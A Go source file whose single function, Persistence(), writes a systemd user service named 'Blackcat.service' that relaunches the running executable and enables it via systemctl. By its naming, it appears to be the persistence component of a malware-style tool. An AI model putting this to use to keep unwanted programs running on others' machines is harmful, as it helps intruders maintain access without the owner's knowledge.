package linux

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
)

func Persistence() error {
	
	const serviceName = "Blackcat.service"

	home, err := os.UserHomeDir()
	if err != nil {
		return err
	}

	executable, err := os.Executable()
	if err != nil {
		return err
	}

	serviceDir := filepath.Join(home, ".config", "systemd", "user")

	if err := os.MkdirAll(serviceDir, 0755); err != nil {
		return err
	}

	service := fmt.Sprintf(`[Unit]
Description=Blackcat Background Application

[Service]
Type=simple
ExecStart="%s"
Restart=on-failure
RestartSec=5

[Install]
WantedBy=default.target
`, executable)

	servicePath := filepath.Join(serviceDir, serviceName)

	if err := os.WriteFile(servicePath, []byte(service), 0644); err != nil {
		return err
	}

	commands := [][]string{
		{"--user", "daemon-reload"},
		{"--user", "enable", "--now", serviceName},
	}

	for _, args := range commands {
		cmd := exec.Command("systemctl", args...)
		if output, err := cmd.CombinedOutput(); err != nil {
			return fmt.Errorf("%w: %s", err, output)
		}
	}

	return nil
}